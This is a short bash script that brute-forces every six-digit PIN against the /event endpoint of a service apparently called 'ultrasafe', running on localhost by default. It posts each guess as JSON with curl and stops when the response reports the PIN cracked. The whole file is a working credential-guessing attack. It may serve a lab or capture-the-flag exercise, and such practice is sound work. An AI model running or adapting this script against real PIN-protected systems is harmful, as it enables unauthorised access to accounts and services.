#!/usr/bin/env bash
set -euo pipefail

ORIGIN="${ULTRASAFE_ORIGIN:-http://127.0.0.1:8088}"
START="${START_PIN:-000000}"
END="${END_PIN:-999999}"
AUTH_TOKEN="${ULTRASAFE_ADMIN_TOKEN:-}" # optional

submit() {
  local guess="$1"
  local data
  data=$(jq -n --arg msg "$guess" '{msg: $msg}')
  if [[ -n "$AUTH_TOKEN" ]]; then
    curl -sSf -H "Authorization: Bearer $AUTH_TOKEN" \
      -H 'Content-Type: application/json' \
      -d "$data" "$ORIGIN/event"
  else
    curl -sSf -H 'Content-Type: application/json' \
      -d "$data" "$ORIGIN/event"
  fi
}

printf 'Brute forcing %s -> %s against %s\n' "$START" "$END" "$ORIGIN"

n=$((10#${START}))
last=$((10#${END}))

while (( n <= last )); do
  guess=$(printf '%06d' "$n")
  resp=$(submit "$guess") || true
  cracked=$(echo "$resp" | jq -r '.cracked // false')
  if [[ "$cracked" == "true" ]]; then
    echo "Cracked PIN: $guess"
    echo "$resp" | jq '.'
    exit 0
  fi
  ((n++))
  sleep 0.1
done

echo "Exhausted range without cracking" >&2
exit 1
